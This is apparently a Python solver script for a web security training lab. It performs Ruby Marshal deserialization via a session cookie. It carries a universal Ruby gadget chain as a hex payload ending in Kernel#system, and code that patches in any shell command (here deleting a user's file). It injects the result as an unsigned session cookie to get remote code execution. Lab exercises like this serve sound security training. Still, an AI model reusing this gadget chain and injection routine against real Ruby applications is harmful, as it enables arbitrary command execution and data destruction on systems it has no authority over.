import sys
import os
import base64
import binascii
from urllib.parse import quote
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../.."))
from utils.base import LabSession

lab = LabSession()

lab.login("wiener", "peter")

# Session cookie is raw Marshal bytes base64-encoded (no signing/encryption)
# Universal Ruby gadget chain from devcraft.io (vakzz) — works on Ruby 2.0–3.0.2
# Chain: Gem::Requirement -> TarReader -> BufferedIO -> WriteAdapter -> RequestSet#resolve -> Kernel#system
#
# Base payload runs `id`; we patch the Marshal bytes to run our command instead.
# In Marshal encoding, the @git_set string "id" is:
#   49 22 07 69 64 06 3b 0c 54
#   (IVar, String, len=2, 'i','d', 1-ivar, :E symbol ref, true=UTF-8)
BASE_PAYLOAD_HEX = (
    "04085b08631547656d3a3a5370656346657463686572631347656d3a3a496e7374616c6c65"
    "72553a1547656d3a3a526571756972656d656e745b066f3a1c47656d3a3a5061636b616765"
    "3a3a546172526561646572063a0840696f6f3a144e65743a3a4275666665726564494f073b"
    "076f3a2347656d3a3a5061636b6167653a3a5461725265616465723a3a456e747279073a0a"
    "407265616469003a0c40686561646572492208616161063a0645543a124064656275675f6f"
    "75747075746f3a164e65743a3a577269746541646170746572073a0c40736f636b65746f3a"
    "1447656d3a3a52657175657374536574073a0d406769745f7365744922076964063b0c543a"
    "0a40736574736f3b0e073b0f6d0b4b65726e656c3a0f406d6574686f645f69643a0b737973"
    "74656d3b133a0c7265736f6c7665"
)

COMMAND = "rm /home/carlos/morale.txt"

# Marshal small-integer encoding: length byte = len + 5 (for 1 <= len <= 122)
cmd_len_byte = len(COMMAND) + 5
cmd_hex = COMMAND.encode().hex()
old_hex = "4922076964063b0c54"
new_hex = f"4922{cmd_len_byte:02x}{cmd_hex}063b0c54"

patched_hex = BASE_PAYLOAD_HEX.replace(old_hex, new_hex)
assert old_hex not in patched_hex, "Patch failed"

payload_bytes = bytes.fromhex(patched_hex)
b64_payload = base64.b64encode(payload_bytes).decode()

lab.info(f"Command: {COMMAND}")
lab.info(f"Payload length: {len(payload_bytes)} bytes")

# Inject as the session cookie (URL-encode the base64 padding)
lab.session.cookies.set("session", quote(b64_payload))

# Any request triggers deserialization; 500 is expected, command runs before the error
resp = lab.get("/")
lab.info(f"Response: {resp.status_code}")

lab.check_solved()
